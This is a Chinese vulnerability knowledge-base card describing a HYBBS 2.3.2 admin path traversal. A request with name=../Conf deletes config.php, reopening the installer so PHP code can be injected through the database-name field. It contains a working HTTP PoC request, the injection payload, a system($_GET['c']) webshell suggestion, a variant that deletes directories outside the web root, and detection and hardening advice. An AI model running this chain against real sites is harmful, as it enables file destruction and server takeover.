---
id: web-php-rce-hybbs-plugin-del-deldir-traversal-conf-delete-reinstall
title: HYBBS 后台插件删除 deldir 目录穿越：name=../Conf 递归删除 config.php，重装安装器可再注入配置
type: scenario
domain: web
path: web/php/rce
technique: hybbs-plugin-del-deldir-traversal-directory-delete
tags:
- php
- hybbs
- cms
- path-traversal
- arbitrary-file-delete
- logic-flaw
- reinstall
cve: []
severity: high
confidence: medium
affected_versions: HYBBS 2.3.2（原文审计版本）
status: verified
created: '2026-11-17'
updated: '2026-11-17'
verification:
  verified_by: verifier-V886
  verified_at: '2026-11-17T03:33:24+08:00'
  notes: 已对照原文与 57 张截图核对：图12 /install/ 提示『你已经安装过，如果需要重装请将 /Conf/config.php删除』；图14 Burp 中 name=../Conf&gn=del；图17/21 Admin::code 的 del 分支 deldir(PLUGIN_PATH."{$name}",false,true) 后返回『删除成功』；图19 deldir 实现只跳过 . .. log.php、不校验路径归属；图20 调试显示 PLUGIN_PATH/../Conf/config.ba* 被 unlink；图22 Conf/config.php 变空配置；图24 访问 /install/ 进入 HYBBS 安装程序；图25 数据库名输入 hybbs",phpinfo(),"。注意：原文只演示到输入恶意数据库名，未给出重装后 phpinfo 执行截图，卡中已注明『重装注入部分原文未给出执行截图，按同类安装器注入模式复现』并将 confidence 定为 medium，最终 RCE 尾段依据关联已 verified 卡 web-php-rce-install-config-unescaped-dbname；删除+解锁重装本身已实测。PoC 未本机复跑。affected_versions 标注为 HYBBS 2.3.2（原文审计版本）。dedup：与 DedeCMS/wuzhicms 删除穿越为同模式不同产品，dedup_review 成立。无 sources/source_url。
url: /docs/web/php/rce/web-php-rce-hybbs-plugin-del-deldir-traversal-conf-delete-reinstall/
draft: false
kb_aliases:
- HYBBS 任意目录删除
- HYBBS deldir 穿越
- HYBBS 删除 config.php 重装
- HYBBS 逻辑漏洞 getshell
---

## 一句话结论

HYBBS 2.3.2 后台插件删除操作（`?admin/code.html`，gn=del）把 POST 的 `name` 直接拼成 `PLUGIN_PATH . "{$name}"` 交给 `deldir()` 递归删除，且未过滤 `..`；提交 `name=../Conf` 即可删除 `Conf/config.php` 等配置，使安装锁失效、重新访问 `/install/` 进入重装流程，再在安装参数（如数据库名）中注入 PHP 代码写入配置，最终代码执行。

## 原理

- Admin 控制器的 code 方法在 `$gn == 'del'` 时执行：
  - `deldir(PLUGIN_PATH . "{$name}", false, true);`
  - `$name` 来自 `X("post.name")`，没有任何 `../` 过滤或路径规范化。
- `deldir($dir, ...)` 递归遍历目录并 `@unlink` 文件，只跳过 `.`、`..`、`log.php`，不校验最终路径是否仍在插件目录内；`PLUGIN_PATH . "../Conf"` 归一化后即 `Conf` 目录。
- 删除 `Conf/config.php` 后，HYBBS 的已安装标记消失，访问 `/install/` 不再提示「你已经安装过，如果需要重装请将 /Conf/config.php 删除」，而是进入安装向导。
- 安装向导把数据库名等参数拼进 `Conf/config.php`；这类安装器普遍未转义（参见关联卡），提交形如 `hybbs",phpinfo(),"` 的数据库名即可在重装时把 PHP 代码写入配置，访问配置文件或触发其包含即执行。
- 本质是两条可控性叠加：任意目录删除（完整性破坏 + 绕过安装锁）与安装器配置注入；即使安装器校验较好，单独删除 `Conf`、插件目录或其它业务数据也能造成破坏或被用于重置管理员等后续利用。

## 触发条件

- 已登录 HYBBS 后台（管理员）。
- 目标为存在该 deldir 调用链的 HYBBS 版本（原文审计 2.3.2）。
- Web 进程对 `Conf` 目录有写/删权限（默认部署）。
- 重装 RCE 还需 `/install/` 可访问且安装器参数未转义（多数老版本 CMS 满足）。

## 利用步骤

1. 登录后台，抓取插件删除请求（`?admin/code.html`，`gn=del`）。
2. 把 `name` 改为 `../Conf`，提交后服务端执行 `deldir(PLUGIN_PATH."../Conf")`，删除 Conf 下的 config.php 等文件；页面返回「删除成功」。
3. 访问 `/install/`，确认进入 HYBBS 安装向导。
4. 按安装流程填写数据库信息，在数据库名中注入 PHP 代码（如 `hybbs",phpinfo(),"`），完成安装。
5. 访问生成的配置文件（或经包含/自动加载路径触发），代码执行；替换为 `system($_GET['c'])` 等载荷 getshell。

## PoC

```http
POST /?admin/code.html HTTP/1.1
Content-Type: application/x-www-form-urlencoded

name=../Conf&gn=del
```

```text
# 删除后 Conf/config.php 消失（或重新生成空配置），访问：
GET /install/    -> 进入安装向导
# 数据库名填：hybbs",phpinfo(),"
# 完成后访问配置文件触发 phpinfo（重装注入部分原文未给出执行截图，按同类安装器注入模式复现）
```

## 变体与关联

- [[web-php-rce-install-config-unescaped-dbname]]：安装向导数据库名未转义写入 config.php 的通用链；本卡的删除 config.php 正是触发该校安装流程的前置步骤（该原文环境为前台 install/call.php）。
- [[web-php-ibos-database-restore-key-unlink-traversal]]：另一款 CMS 后台备份恢复参数穿越删除（只滤正斜杠，Windows 反斜杠绕过），同为后台删除穿越。
- [[web-php-rce-hybbs-plugin-template-name-code-injection-conf-php]]：同一 HYBBS 后台的配置写入代码注入，可与本卡的删除重装路径组合。
- 变体：`name=../../` 可删除 Web 根之外的其它目录内容；也可删除插件目录本身重置/破坏业务功能。Windows/Linux 均可（`..` 通用）。

## 检测与防御

- 检测：后台插件删除请求的 name 含 `..`、`/`、`\`；`Conf/config.php` 被删除或修改；安装目录在已安装状态下被访问；安装请求中的数据库名等参数含引号、括号、`phpinfo`/`system`。
- 防御：删除前对路径做 `realpath` 并校验必须在 `PLUGIN_PATH` 内，过滤 `..`；安装完成后删除 `/install/` 或加不可绕过的安装锁并在安装接口校验；安装器写配置使用 `var_export`/白名单。
- 加固：后台强口令与访问控制；对 Conf 目录与 config.php 做文件完整性监控；配置目录移出 Web 根。
